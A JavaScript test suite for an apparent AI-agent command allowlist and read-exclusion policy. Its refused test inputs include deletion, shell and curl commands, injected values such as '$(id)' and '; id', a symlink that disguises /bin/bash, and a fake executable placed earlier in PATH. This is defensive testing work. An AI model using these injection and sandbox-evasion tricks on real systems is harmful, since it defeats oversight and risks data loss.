import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, realpath, mkdir, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { Store } from '../src/core/store.js';
import { Engine } from '../src/engine.js';
import { parseAllowedCommand, normalizeAllowedCommands, matchAllowedCommand, pinEntries, whichReal } from '../src/goals/quiet/allowed-commands.js';
import { symlinkSync, chmodSync } from 'node:fs';
import { actorOf, PUBLIC_ACTOR } from '../src/core/actor.js';
import { quietReady } from './helpers/quiet-v2.js';
import { quietApprove } from '../src/goals/quiet/tool-decision.js';

// 정책 allowedCommands: 사용자가 승인한 명령만, 정해진 인자 형식과 작업 폴더·읽기 폴더 안 경로로만 방해금지 중에도 실행된다.
async function world(t) {
  const base = await realpath(await mkdtemp(path.join(os.tmpdir(), 'rt-allowed-cmd-'))), folder = path.join(base, 'work'), ref = path.join(base, 'ref');
  await mkdir(folder);await mkdir(ref);await writeFile(path.join(folder, 'a.txt'), 'a');await writeFile(path.join(ref, 'r.txt'), 'r');
  const store = new Store(), engine = new Engine(store, { now: () => 1_000_000 });
  t.after(async () => { await engine.shutdown(); store.close(); });
  const project = engine.createProject({ name: 'C' });
  const seats = await quietReady(engine, store, project.id, { folder });
  const run = await engine.createRun({ projectId: project.id, sessionId: seats.worker.id, decisionFlow: false, goal: '일', criteria: [{ id: 'c', label: '확인', type: 'actor' }] });
  const p = store.get('projects', project.id);p.autonomyPolicy.readFolders = [ref];store.put('projects', p);
  engine.setProjectQuietMode(project.id, true);
  const decide = command => engine.quietToolDecision(engine.run(run.id), { tool: 'Bash', input: { command } });
  return { base, folder, ref, store, engine, id: project.id, run, decide, get: () => store.get('projects', project.id) };
}

test('the entry format: absolute executable, literal or placeholder arguments only, no shell characters; deletion, shell, network and interpreter-with-placeholder entries are refused', () => {
  assert.deepEqual(parseAllowedCommand('/usr/bin/shasum -a 256 <read>').entry, { exe: '/usr/bin/shasum', args: ['-a', '256', '<read>'] });
  assert.equal(parseAllowedCommand('/bin/cp <read> <write>').canonical, '/bin/cp <read> <write>');
  for (const bad of ['shasum -a 256 <read>', '/bin/rm -rf <write>', '/usr/bin/curl http://x', '/bin/bash -c x', '/usr/bin/node <read>', '/usr/bin/shasum <read> | cat', '/usr/bin/shasum $(id)', "/usr/bin/shasum 'a b'",
    '/usr/bin/shasum <weird>', '/usr/bin/shasum ../x', '/usr/bin/shasum  -a', '', '/usr/bin/shasum a;b']) assert.ok(parseAllowedCommand(bad).error, bad);
  assert.ok(parseAllowedCommand('/usr/bin/node /abs/path/measure.mjs --small').entry, 'an interpreter with a fixed literal script is allowed');
  assert.ok(normalizeAllowedCommands(new Array(21).fill('/usr/bin/shasum <read>')).error, 'at most 20');
  assert.deepEqual(normalizeAllowedCommands(['/usr/bin/shasum -a 256 <read>', '/usr/bin/shasum -a 256 <read>']).value, ['/usr/bin/shasum -a 256 <read>'], 'duplicates fold');
});

test('quiet decision: a command that is not in the policy is refused; an added pattern is allowed; arguments outside the pattern, paths outside the folders and shell characters are refused', async t => {
  const w = await world(t), { decide } = w;
  assert.equal((await decide(`/usr/bin/shasum -a 256 ${w.folder}/a.txt`)).allow, false, 'not in the policy yet');
  w.engine.setProjectQuietMode(w.id, false);
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: w.get().autonomyPolicy.revision, allowedCommands: ['/usr/bin/shasum -a 256 <read>', '/bin/cp <read> <write>'] });
  w.engine.setProjectQuietMode(w.id, true);
  assert.equal((await decide(`/usr/bin/shasum -a 256 ${w.folder}/a.txt`)).allow, true, 'a work folder file');
  assert.equal((await decide(`shasum -a 256 ${w.ref}/r.txt`)).allow, true, 'a read folder file, command by its bare name');
  assert.equal((await decide(`/usr/bin/shasum -a 256 a.txt`)).allow, true, 'a relative path resolves against the work folder');
  assert.equal((await decide(`/bin/cp ${w.ref}/r.txt ${w.folder}/copy.txt`)).allow, true, 'read from the read folder, write inside the work folder');
  const refuse = async (command, pattern) => { const r = await decide(command);assert.equal(r.allow, false, command);assert.match(r.message, pattern, command); };
  await refuse(`/usr/bin/shasum -a 512 ${w.folder}/a.txt`, /형식에 맞지 않습니다/);
  await refuse(`/usr/bin/shasum -a 256 ${w.folder}/a.txt ${w.folder}/a.txt`, /인자 수/);
  await refuse(`/usr/bin/shasum -a 256 ${w.base}/outside.txt`, /밖 경로/);
  await refuse(`/usr/bin/shasum -a 256 -x`, /밖 경로|형식/);
  await refuse(`/bin/cp ${w.folder}/a.txt ${w.ref}/r2.txt`, /작업 폴더 밖/, );
  await refuse(`/bin/cp ${w.ref}/r.txt /etc/hosts`, /밖 경로|반드시 멈출 일/);
  for (const command of [`/usr/bin/shasum -a 256 ${w.folder}/a.txt | cat`, `/usr/bin/shasum -a 256 ${w.folder}/a.txt; id`, `/usr/bin/shasum -a 256 $(echo ${w.folder}/a.txt)`, `/usr/bin/shasum -a 256 ${w.folder}/a.txt > ${w.folder}/o`, 'sh -c "/usr/bin/shasum -a 256 a.txt"'])
    assert.equal((await decide(command)).allow, false, command);
  assert.equal((await decide('rm -rf x')).allow, false);
  // 반드시 멈출 일은 목록으로 풀 수 없다: rm은 올릴 수 없고, 올려도 판정 순서상 앞선다
  w.engine.setProjectQuietMode(w.id, false);
  await assert.rejects(() => w.engine.setAutonomyPolicy(w.id, { expectedRevision: w.get().autonomyPolicy.revision, allowedCommands: ['/bin/rm -rf <write>'] }), error => error.status === 400);
});

test('adding a command: the policy route needs the widening permission, needs of kind allowedCommand are added by the one-click flow, and matched entries show as covered', async t => {
  const w = await world(t), { needsGap } = await import('../src/goals/quiet/needs.js');
  const needs = [{ kind: 'allowedCommand', value: '/usr/bin/shasum -a 256 <read>' }, { kind: 'allowedCommand', value: '/bin/rm -rf <write>' }];
  assert.equal(needsGap(w.get(), needs).length, 2);
  const stored = w.engine.recordQuietDecision(w.id, { kind: 'access_denied', decidedBy: 'lead', followUp: 'resume', summary: '명령 필요', runId: w.run.id, needs });
  const listed = w.engine.quietDecisionList(w.id, { group: 'resume' }).items[0].needs;
  assert.deepEqual(listed.map(n => [n.kind, n.auto, n.covered]), [['allowedCommand', true, false], ['allowedCommand', false, false]], 'the deletion entry cannot be added automatically');
  const done = await w.engine.addNeedsAndRestart(w.id, stored.id, { actor: actorOf({ publicReq: true, verified: true }) });
  assert.equal(done.policyChanged, true);assert.deepEqual(done.manual.map(n => n.value), ['/bin/rm -rf <write>']);
  assert.deepEqual(w.get().autonomyPolicy.allowedCommands, ['/usr/bin/shasum -a 256 <read>']);
  assert.equal(needsGap(w.get(), needs).length, 1, 'the added entry is covered');
  assert.equal((await w.decide(`shasum -a 256 ${w.folder}/a.txt`)).allow, true);
  const { require } = await import('../src/core/permissions.js');
  assert.throws(() => require(PUBLIC_ACTOR, 'widenPolicy'), error => error.status === 403);
});

test('hardening: scripts and executables the agent can edit are refused, read-folder scripts are hash-pinned, names resolve through PATH and realpath, options are never <arg>, command-running tools cannot be listed', async t => {
  const w = await world(t), policy = () => w.get().autonomyPolicy, rev = () => policy().revision;
  const node = whichReal('node');
  const script = path.join(w.folder, 'measure.mjs'), safeScript = path.join(w.ref, 'measure.mjs');
  await writeFile(script, 'console.log(1)');await writeFile(safeScript, 'console.log(2)');
  w.engine.setProjectQuietMode(w.id, false);
  const set = list => w.engine.setAutonomyPolicy(w.id, { expectedRevision: rev(), allowedCommands: list });
  // 1. 작업 폴더 안 스크립트·실행 파일은 등록부터 거절
  await assert.rejects(() => set([`${node} ${script}`]), error => error.status === 400 && /작업 폴더 안의 스크립트/.test(error.message));
  const inside = path.join(w.folder, 'tool.sh');await writeFile(inside, '#!/bin/sh\n');chmodSync(inside, 0o755);
  await assert.rejects(() => set([`${inside} <read>`]), error => error.status === 400 && /작업 폴더 안의 실행 파일/.test(error.message));
  // 읽기 폴더 안 스크립트는 허용하고 해시를 고정한다
  await set([`${node} ${safeScript}`]);
  const pins = policy().allowedPins[`${node} ${safeScript}`].files;
  assert.ok(pins[await realpath(safeScript)] && pins[await realpath(node)], 'the script and the interpreter are pinned');
  w.engine.setProjectQuietMode(w.id, true);
  assert.equal((await w.decide(`${node} ${safeScript}`)).allow, true);
  await writeFile(safeScript, 'console.log("changed")');
  const changed = await w.decide(`${node} ${safeScript}`);
  assert.equal(changed.allow, false);assert.match(changed.message, /고정한 파일이 바뀌었습니다/);
  // 이미 있는 항목을 다시 저장해도 해시를 새로 찍지 않는다(바뀐 파일을 조용히 받아들이지 않는다)
  w.engine.setProjectQuietMode(w.id, false);
  await set([`${node} ${safeScript}`]);
  assert.equal(policy().allowedPins[`${node} ${safeScript}`].files[await realpath(safeScript)], pins[await realpath(safeScript)], 'the old pin is kept');
  // 2. 링크로 숨긴 셸·삭제 도구, 작업 폴더에 둔 같은 이름의 가짜 실행 파일
  const link = path.join(w.ref, 'harmless');symlinkSync('/bin/bash', link);
  await assert.rejects(() => set([`${link} <read>`]), error => error.status === 400 && /링크를 따라간/.test(error.message));
  // 3. 다른 도구를 실행시키는 옵션을 받는 도구는 올릴 수 없고 <arg>는 옵션을 받지 않는다
  for (const tool of ['/usr/bin/find', '/usr/bin/git', '/usr/bin/tar', '/usr/bin/vim', '/usr/bin/less'])
    if (whichReal(tool)) await assert.rejects(() => set([`${tool} <read>`]), error => error.status === 400, tool);
  await set(['/usr/bin/shasum -a 256 <arg>']);
  w.engine.setProjectQuietMode(w.id, true);
  assert.equal((await w.decide('shasum -a 256 --help')).allow, false, 'an option is not an <arg>');
  assert.equal((await w.decide('shasum -a 256 name.txt')).allow, true, 'a plain name is');
});

test('names resolve through PATH and realpath: a different file with the same name earlier in PATH does not match; an unresolvable name is refused; the registered path itself matches', async t => {
  const w = await world(t), fake = path.join(w.ref, 'bin');await mkdir(fake);
  await writeFile(path.join(fake, 'shasum'), '#!/bin/sh\n');chmodSync(path.join(fake, 'shasum'), 0o755);
  w.engine.setProjectQuietMode(w.id, false);
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: w.get().autonomyPolicy.revision, allowedCommands: ['/usr/bin/shasum -a 256 <read>'] });
  const p = w.get().autonomyPolicy, ctx = env => ({ pins: p.allowedPins, work: w.folder, env, resolve: v => path.resolve(w.folder, v), inside: () => true });
  const real = await realpath('/usr/bin/shasum');
  assert.equal(matchAllowedCommand(p.allowedCommands, 'shasum -a 256 a.txt', ctx({ PATH: '/usr/bin:/bin' })).ok, true);
  assert.equal(matchAllowedCommand(p.allowedCommands, 'shasum -a 256 a.txt', ctx({ PATH: `${fake}:/usr/bin` }))?.ok ?? null, null, 'the fake earlier in PATH is a different file: no entry for it');
  assert.equal(matchAllowedCommand(p.allowedCommands, `${real} -a 256 a.txt`, ctx({ PATH: '' })).ok, true, 'the real path matches by itself');
  assert.equal(matchAllowedCommand(p.allowedCommands, 'shasum -a 256 a.txt', ctx({ PATH: '/nowhere' }))?.ok ?? null, false, 'a name that cannot be resolved is refused (the same name is registered)');
  assert.equal(matchAllowedCommand(p.allowedCommands, 'ls a', ctx({ PATH: '/usr/bin:/bin' })), null);
  assert.equal(matchAllowedCommand(p.allowedCommands, 'shasum -a 256 -x', ctx({ PATH: '/usr/bin:/bin' })).ok, false, 'an option-like value is not a path');
});

test('screens: the add-and-restart row shows the raw command with the meaning of each placeholder and the hash pin; a stalled quiet project is shown at the top of the decision box and on the home card', async () => {
  const { resumeRow } = await import('../public/views/render-quiet-record.js');
  const html = resumeRow({ id: 'd1', kind: 'access_denied', kindLabel: '접근 거절', decidedBy: 'lead', at: 1, summary: '명령 필요', goalTitle: '목표',
    needs: [{ kind: 'allowedCommand', value: '/usr/bin/shasum -a 256 <read>', covered: false, auto: true }] }, false);
  assert.match(html, /\/usr\/bin\/shasum -a 256 &lt;read&gt;/);assert.match(html, /작업 폴더나 읽기 폴더 안의 경로/);assert.match(html, /sha256으로 고정/);assert.match(html, /data-qr-needs="d1"/);
  const { renderStallNotes, stallLine } = await import('../public/views/render-decisions.js');
  const stalled = { id: 'p', name: '분류 모델', quietMode: { enabled: true }, quietStall: { since: 1, reason: '진행 중인 목표가 없고 보류된 계획만 남아 있습니다.' } };
  assert.match(renderStallNotes([stalled]), /멈춘 것으로 보임/);assert.match(renderStallNotes([stalled]), /role="alert"/);
  assert.equal(renderStallNotes([{ ...stalled, quietMode: { enabled: false } }, { id: 'q', name: 'x' }]), '', 'only a quiet-on project with the mark');
  assert.match(stallLine(stalled), /보류된 계획/);
});

test('registration limits fit the real measurement commands (N9, N10, N12, N13 shapes at this machine\'s path lengths); an over-long token says which limit it hit', () => {
  const home = '/Users/labuser1', wt = `${home}/Project/labproj/.local/worktrees/trial-restart`, rev = '0123456789abcdef0123456789abcdef01234567';
  const pins = `${wt}/.local/labproj/eval/eval-repro-v1/${rev}/pins`, ap = `${home}/.local/share/agent-roundtable/approved/1a2b3c4d`, sha = 'a'.repeat(64);
  const commands = [
    `/opt/homebrew/bin/node ${ap}/hash-pins.mjs --app=${home}/Project/labproj --out=${pins}/file-pins.json`,
    `/opt/homebrew/bin/node ${home}/Project/labproj/scripts/dump-prompts.mjs --out=${pins}/prompt-files/`,
    `/opt/homebrew/bin/node ${home}/Project/labproj/scripts/classify-input.mjs --in=${wt}/.local/labproj/eval/eval-repro-v1/samples/frozen-v1.jsonl --out=${wt}/.local/labproj/eval/eval-repro-v1/${rev}/classify.json`,
    `/opt/homebrew/bin/node ${ap}/run-baseline.draft.mjs --app=${home}/Project/labproj --model-repo=${wt} --samples=${wt}/.local/labproj/eval/eval-repro-v1/samples/frozen-v1.jsonl --samples-sha256=${sha} --out=${wt}/.local/labproj/eval/eval-repro-v1/${rev} --app-revision=${rev} --model-file=${wt}/.local/trial-restart/models/imat-Q4KM-ple2.gguf --model-sha256=${sha} --limit=2`];
  for (const c of commands) { assert.ok(c.length > 400 || c.split(' ').some(t => t.length > 120), 'the shape is long enough to have hit the old limits'); const parsed = parseAllowedCommand(c); assert.ok(parsed.entry, parsed.error || c); assert.equal(parsed.canonical, c); }
  assert.equal(normalizeAllowedCommands(commands).value.length, 4);
  const tooLong = parseAllowedCommand(`/opt/homebrew/bin/node /abs/s.mjs --out=/${'a'.repeat(520)}`);
  assert.match(tooLong.error, /토큰이 \d+자로 한도 512자를 넘습니다/);
  assert.match(parseAllowedCommand(`/usr/bin/shasum ${Array.from({ length: 13 }, (_, i) => `a${i}`).join(' ')}`).error, /인자가 13개로 한도 12개를 넘습니다/);
  assert.match(parseAllowedCommand(`/usr/bin/shasum ${Array.from({ length: 11 }, () => 'a'.repeat(200)).join(' ')}`).error, /한 줄 한도 2000자/);
  assert.ok(parseAllowedCommand('/opt/homebrew/bin/node /abs/s.mjs ../x').error, '.. is still refused');
  assert.ok(parseAllowedCommand('/opt/homebrew/bin/node /abs/s.mjs a;b').error, 'metacharacters are still refused');
});

test('interpreter entries: option values that are paths are plain literals (only absolute-path tokens are scripts to pin); options that load or run other code are refused', async t => {
  const dir = await realpath(await mkdtemp(path.join(os.tmpdir(), 'rt-allowed-opt-'))), script = path.join(dir, 's.mjs');
  await writeFile(script, 'x');
  const pinned = pinEntries([`${process.execPath} ${script} --app=/not/a/file --out=/not/yet/out.json`], { work: path.join(dir, 'work') });
  assert.ok(pinned.pins, pinned.error);
  assert.ok(Object.keys(Object.values(pinned.pins)[0].files).includes(script), 'the script itself is still pinned');
  assert.match(pinEntries([`${process.execPath} ${dir}/missing.mjs --out=/x`], { work: null }).error, /스크립트 파일을 찾을 수 없습니다/);
  for (const bad of ['-e x', '-r /a/b.js', '--require=/a/b.js', '--import=/a/b.mjs', '--eval=1', '-p 1', '--input-type=module']) assert.match(parseAllowedCommand(`/opt/homebrew/bin/node ${bad}`).error || '', /코드를 실행하게|인자 토큰/, bad);
  assert.ok(parseAllowedCommand('/opt/homebrew/bin/node --version').entry);
});

// 읽기 제외 경로(정책 readExclude): 읽기 폴더 안이어도 Read·Glob·Grep·읽기 명령·허용 명령의 <read>가 거절된다.
import { normalizeReadExclude, compileReadExclude, isReadExcluded } from '../src/goals/quiet/read-exclude.js';
import { readExcludeDenyRules, readDenyRulesOf, SECRET_DENY_RULES } from '../src/goals/quiet-policy.js';
test('readExclude globs: absolute or name patterns, folders exclude everything under, case-insensitive; bad entries are refused', () => {
  const m = compileReadExclude(['**/sealed-final*.jsonl', '/ref/.local/reviewer/sample-sealed-eval', '**/*SEALED-EVAL*']);
  assert.equal(isReadExcluded('/x/y/Sealed-Final-v1.JSONL', m), true, 'case-insensitive name pattern');
  assert.equal(isReadExcluded('/ref/.local/reviewer/sample-sealed-eval/a/b.json', m), true, 'a folder excludes what is under it');
  assert.equal(isReadExcluded('/x/my-sealed-eval-notes.md', m), true);
  assert.equal(isReadExcluded('/x/sealed-final.json', m), false, 'only the pattern');
  assert.equal(isReadExcluded('/ref/docs/a.md', m), false);
  assert.ok(normalizeReadExclude(['a/../b']).error);assert.ok(normalizeReadExclude([' ']).error);assert.ok(normalizeReadExclude('x').error);assert.ok(normalizeReadExclude(new Array(41).fill('a')).error);
  assert.deepEqual(normalizeReadExclude([' **/a ', '**/a']).value, ['**/a']);
  assert.deepEqual(readExcludeDenyRules({ readExclude: ['**/sealed-final*.jsonl', '/ref/x'] }), ['Read(**/sealed-final*.jsonl)', 'Read(//ref/x)'], 'Claude deny rules: name patterns as they are, absolute paths with //');
});
test('readExclude in quiet mode: Read, Glob, Grep, read commands and allowed-command <read> refuse excluded paths, also through a link and with other letter case; folder searches in a reference folder are refused', async t => {
  const w = await world(t), { decide } = w;
  await mkdir(path.join(w.ref, 'sealed'));await writeFile(path.join(w.ref, 'sealed', 'secret-SEALED-EVAL.jsonl'), 'x');await writeFile(path.join(w.ref, 'ok.md'), 'ok');
  const p = w.get();p.autonomyPolicy.readExclude = ['**/*sealed-eval*', '**/sealed'];p.autonomyPolicy.tools.safeCommands = [...p.autonomyPolicy.tools.safeCommands, 'cat'];p.autonomyPolicy.allowedCommands = ['/usr/bin/shasum -a 256 <read>'];
  p.autonomyPolicy.allowedPins = { '/usr/bin/shasum -a 256 <read>': { files: { [await realpath('/usr/bin/shasum')]: (await import('node:crypto')).createHash('sha256').update((await import('node:fs')).readFileSync('/usr/bin/shasum')).digest('hex') } } };
  w.store.put('projects', p);
  const read = (tool, input) => w.engine.quietToolDecision(w.engine.run(w.run.id), { tool, input });
  assert.equal((await read('Read', { file_path: path.join(w.ref, 'ok.md') })).allow, true, 'a normal reference file is still readable');
  assert.equal((await read('Read', { file_path: path.join(w.ref, 'sealed', 'secret-SEALED-EVAL.jsonl') })).allow, false, 'excluded by folder and name');
  assert.match((await read('Read', { file_path: path.join(w.ref, 'sealed', 'x') })).message, /읽기 제외 경로/);
  assert.equal((await read('Read', { file_path: path.join(w.ref, 'SEALED', 'secret-sealed-eval.jsonl') })).allow, false, 'other letter case');
  symlinkSync(path.join(w.ref, 'sealed', 'secret-SEALED-EVAL.jsonl'), path.join(w.folder, 'innocent.txt'));
  assert.equal((await read('Read', { file_path: path.join(w.folder, 'innocent.txt') })).allow, false, 'a link in the work folder to an excluded file is refused');
  assert.equal((await read('Grep', { pattern: 'x', path: w.ref })).allow, false, 'searching the whole reference folder is refused');
  assert.equal((await read('Glob', { pattern: '**/*', path: w.ref })).allow, false, 'globbing the reference folder is refused when exclusions exist');
  assert.equal((await read('Glob', { pattern: `${w.ref}/**/*.jsonl` })).allow, false, 'an absolute pattern into the reference folder is refused');
  assert.equal((await read('Glob', { pattern: '*.txt', path: w.folder })).allow, true, 'the work folder is searched as before');
  assert.equal((await read('Read', { file_path: path.join(w.ref, 'ok.md') })).allow, true);
  assert.equal((await decide(`cat ${path.join(w.ref, 'sealed', 'secret-SEALED-EVAL.jsonl')}`)).allow, false, 'a read command on an excluded file');
  assert.equal((await decide(`cat ${path.join(w.ref, 'ok.md')}`)).allow, true);
  assert.equal((await decide(`/usr/bin/shasum -a 256 ${path.join(w.ref, 'sealed', 'secret-SEALED-EVAL.jsonl')}`)).allow, false, 'allowed command <read> refuses an excluded file');
  assert.equal((await decide(`/usr/bin/shasum -a 256 ${path.join(w.ref, 'ok.md')}`)).allow, true);
});
test('readExclude policy route: saved with a revision, removing an entry needs the widening permission, quiet mode locks it', async t => {
  const w = await world(t), id = w.id;
  w.engine.setProjectQuietMode(id, false);
  const rev = () => w.get().autonomyPolicy.revision;
  const saved = await w.engine.setAutonomyPolicy(id, { expectedRevision: rev(), readExclude: ['**/sealed-final*.jsonl', ' **/*sealed-eval* '] });
  assert.deepEqual(saved.policy.readExclude, ['**/sealed-final*.jsonl', '**/*sealed-eval*']);
  await assert.rejects(() => w.engine.setAutonomyPolicy(id, { expectedRevision: rev(), readExclude: ['a/../b'] }), error => error.status === 400);
  const view = await w.engine.autonomyPolicyView(id);
  assert.deepEqual(view.policy.readExclude, ['**/sealed-final*.jsonl', '**/*sealed-eval*']);
});

test('the goal text context and the lead/review prompts list the approved commands and the excluded paths (a decision must not say a registered command is missing)', async t => {
  const w = await world(t);
  const p = w.get();p.autonomyPolicy.allowedCommands = ['/usr/bin/shasum -a 256 <read>'];p.autonomyPolicy.readExclude = ['**/*sealed-eval*'];w.store.put('projects', p);
  const context = w.engine.goalAccessContext(w.get());
  assert.match(context, /사용자가 승인한 명령[^\n]*\/usr\/bin\/shasum -a 256 <read>/);assert.match(context, /읽을 수 없는 경로[^\n]*\*\*\/\*sealed-eval\*/);
  const { leadPrompt } = await import('../src/goals/quiet/delegate/prompts.js').then(m => ({ leadPrompt: m.buildLeadPrompt || m.leadPrompt || null }));
  if (leadPrompt) { const text = leadPrompt(w.get(), { id: 'i', kind: 'confirm', summary: 'x' }, []);assert.match(String(text), /allowedCommands/);assert.match(String(text), /readExclude/); }
});

import { readDenyApplied, invocation } from '../src/agents/providers/cli.js';
test('Claude sessions: the exclusion deny rules are verified in the real arguments each delivery; with the check the reference folder Glob is allowed (the rules filter results), without it or for other providers it is refused', async t => {
  const rules = readDenyRulesOf({ readExclude: ['**/*sealed-eval*'] });
  assert.ok(rules.includes('Read(**/*sealed-eval*)') && SECRET_DENY_RULES.every(r => rules.includes(r)), 'the exclusion rules plus the secret-name rules');
  const session = { provider: 'claude', cwd: '/tmp', mode: 'workspace-write', nativeId: 'n', requestedId: 'r' };
  const { args } = invocation(session, { safe: { allow: [], deny: rules }, readExcludeRules: rules }, null, {});
  assert.equal(readDenyApplied(args, rules), true, 'the rule is in the --settings of the argument list');
  assert.equal(readDenyApplied(invocation(session, { safe: { allow: [], deny: [] } }, null, {}).args, rules), false, 'no deny rules in the arguments: not verified');
  assert.equal(readDenyApplied(args, []), false, 'nothing to verify is not a verification');
  const w = await world(t);await mkdir(path.join(w.ref, 'sealed'));
  const p = w.get();p.autonomyPolicy.readExclude = ['**/*sealed-eval*'];w.store.put('projects', p);
  const glob = () => w.engine.quietToolDecision(w.engine.run(w.run.id), { tool: 'Glob', input: { pattern: '**/*', path: w.ref } });
  assert.equal((await glob()).allow, false, 'not verified: refused as before');
  const r = w.engine.run(w.run.id);r.readDeny = { verified: true, rules: [], sessionId: 's', at: 1 };w.store.put('runs', r);
  assert.equal((await glob()).allow, false, 'verified but the rules do not cover the policy: refused');
  r.readDeny = { verified: true, rules, sessionId: 's', at: 1 };w.store.put('runs', r);
  assert.equal((await glob()).allow, true, 'verified rules cover the policy: the folder search is left to the deny rules');
  const grepFolder = () => w.engine.quietToolDecision(w.engine.run(w.run.id), { tool: 'Grep', input: { pattern: 'x', path: w.ref } });
  assert.equal((await grepFolder()).allow, true, 'a whole-folder Grep in a reference folder is allowed once the secret-name deny rules are verified too');
  r.readDeny = { verified: true, rules: readExcludeDenyRules({ readExclude: ['**/*sealed-eval*'] }), sessionId: 's', at: 1 };w.store.put('runs', r);
  assert.equal((await grepFolder()).allow, false, 'with only the exclusion rules verified (no secret-name rules) the whole-folder Grep is still refused');
  assert.equal((await w.engine.quietToolDecision(w.engine.run(w.run.id), { tool: 'Read', input: { file_path: path.join(w.ref, 'x-sealed-eval.json') } })).allow, false, 'a direct Read of an excluded path is still refused here');
});

import { splitCdAnd } from '../src/goals/quiet-policy.js';
test('safe read commands: `cd <folder> && <safe command>` is judged as the folder plus the command; other connectors, folders outside, excluded paths and folder-wide recursion are refused; an absolute path to the real system tool counts as the tool', async t => {
  const w = await world(t), { decide } = w;
  await mkdir(path.join(w.ref, 'sealed'));await writeFile(path.join(w.ref, 'sealed', 'x-sealed-eval.json'), 'x');
  const p = w.get();p.autonomyPolicy.readExclude = ['**/sealed'];p.autonomyPolicy.tools.safeCommands = ['grep', 'cat', 'ls', 'wc'];w.store.put('projects', p);
  const grep = (await import('../src/goals/quiet/allowed-commands.js')).whichReal('grep');
  assert.deepEqual(splitCdAnd('cd /a/b && grep -c X f'), { dir: '/a/b', rest: 'grep -c X f' });
  for (const no of ['cd /a ; rm x', 'cd /a || ls', 'cd /a && ls | wc -l', 'cd /a && ls && cat f', 'cd $(pwd) && ls', 'cd "/a" && ls', 'cd /a && ls > out']) assert.equal(splitCdAnd(no), null, no);
  assert.equal((await decide(`cd ${w.folder} && grep -c a a.txt`)).allow, true, 'work folder + safe command');
  assert.equal((await decide(`cd ${w.folder} && ${grep} -c a a.txt`)).allow, true, 'the real system grep by absolute path is the grep tool');
  assert.equal((await decide(`cd ${w.ref} && grep -c r r.txt`)).allow, true, 'a reference folder is a folder the command may read');
  assert.equal((await decide(`cd ${path.dirname(w.base)} && grep -c a a.txt`)).allow, false, 'a folder outside the work and reference folders');
  assert.equal((await decide(`cd ${w.folder} ; rm a.txt`)).allow, false, 'a semicolon is still refused');
  assert.equal((await decide(`cd ${w.folder} || grep -c a a.txt`)).allow, false);
  assert.equal((await decide(`cd ${w.folder} && grep -c a a.txt | cat`)).allow, false, 'a pipe after && is still refused');
  assert.equal((await decide(`cd ${w.folder} && rm a.txt`)).allow, false, 'a command that is not on the safe list');
  assert.equal((await decide(`cd ${path.join(w.ref, 'sealed')} && grep -c x x-sealed-eval.json`)).allow, false, 'cd into an excluded folder');
  assert.equal((await decide(`cd ${w.ref} && grep -c x sealed/x-sealed-eval.json`)).allow, false, 'an excluded file in the command');
  assert.equal((await decide(`cd ${w.ref} && grep -r x`)).allow, false, 'a recursive search with no operand over a reference folder');
  assert.equal((await decide(`cd ${w.folder} && /tmp/grep -c a a.txt`)).allow, false, 'another file named grep is not the grep tool');
  assert.equal((await decide(`${grep} -c a ${path.join(w.folder, 'a.txt')}`)).allow, true, 'without cd the absolute system tool is also accepted');
});

test('folder-search refusals name the alternatives: Read when the file name is known, a list file or README first otherwise; subfolders follow the same rule', async t => {
  const w = await world(t);
  const refuse = await w.engine.quietToolDecision(w.engine.run(w.run.id), { tool: 'Grep', input: { pattern: 'x', path: w.ref } });
  assert.equal(refuse.allow, false);assert.match(refuse.message, /하위 폴더도 같습니다/);assert.match(refuse.message, /Read/);assert.match(refuse.message, /목록 파일이나 README/);
  const p = w.get();p.autonomyPolicy.readExclude = ['**/*sealed-eval*'];w.store.put('projects', p);
  const glob = await w.engine.quietToolDecision(w.engine.run(w.run.id), { tool: 'Glob', input: { pattern: '**/*', path: w.ref } });
  assert.equal(glob.allow, false);assert.match(glob.message, /목록 파일이나 README/);
});

import { nodeCheckParse } from '../src/goals/quiet-policy.js';
test('node --check <file in the work folder> is a safe command (syntax only, nothing runs); any other option, a running form, a file outside the work folder, an excluded path or another file named node is refused', async t => {
  const w = await world(t), { decide } = w;
  await writeFile(path.join(w.folder, 'a.mjs'), 'export const x = 1;');await writeFile(path.join(w.ref, 'r.mjs'), 'export const y = 2;');
  const node = (await import('../src/goals/quiet/allowed-commands.js')).whichReal('node');
  assert.deepEqual(nodeCheckParse('node --check work/a.mjs'), { file: 'work/a.mjs' });
  for (const no of ['node work/a.mjs', 'node --check -e x', 'node --check --require /a.js a.mjs', 'node --check a.mjs b.mjs', 'node --check a.txt', 'node -c a.mjs', 'node --check a.mjs; id', 'node --check $(id).mjs']) assert.equal(nodeCheckParse(no), null, no);
  assert.equal((await decide(`node --check ${path.join(w.folder, 'a.mjs')}`)).allow, true, 'a file in the work folder');
  assert.equal((await decide(`node --check a.mjs`)).allow, true, 'a relative path is the work folder');
  assert.equal((await decide(`${node} --check ${path.join(w.folder, 'a.mjs')}`)).allow, true, 'the real node by absolute path');
  assert.equal((await decide(`cd ${w.folder} && node --check a.mjs`)).allow, true, 'cd into the work folder first');
  assert.equal((await decide(`node ${path.join(w.folder, 'a.mjs')}`)).allow, false, 'running the file is not allowed');
  assert.equal((await decide(`node --check -e x`)).allow, false, 'another option');
  assert.equal((await decide(`node --check ${path.join(w.ref, 'r.mjs')}`)).allow, false, 'a reference-folder file is outside the work folder');
  assert.equal((await decide(`node --check ${path.join(w.base, 'outside.mjs')}`)).allow, false, 'outside every folder');
  assert.equal((await decide(`${path.join(w.folder, 'node')} --check ${path.join(w.folder, 'a.mjs')}`)).allow, false, 'another file named node');
  await writeFile(path.join(w.folder, 'secret-sealed-eval.mjs'), 'x');const p = w.get();p.autonomyPolicy.readExclude = ['**/*sealed-eval*'];w.store.put('projects', p);
  assert.equal((await decide(`node --check ${path.join(w.folder, 'secret-sealed-eval.mjs')}`)).allow, false, 'an excluded path');
  assert.match(w.engine.goalAccessContext(w.get()), /node --check <작업 폴더 안 파일>.*파일마다 명령을 하나씩 따로/s, 'in quiet mode the goal text tells the agent it can check syntax, one command per file');
  w.engine.setProjectQuietMode(w.id, false);
  assert.doesNotMatch(w.engine.goalAccessContext(w.get()), /node --check/, 'outside quiet mode the context stays as it was (nothing to add)');
});

// 결함 10: 방해금지 중 거절된 명령이 「필요한 접근」으로 남고 결정함에서 정책에 더하고 다시 시작할 수 있다.
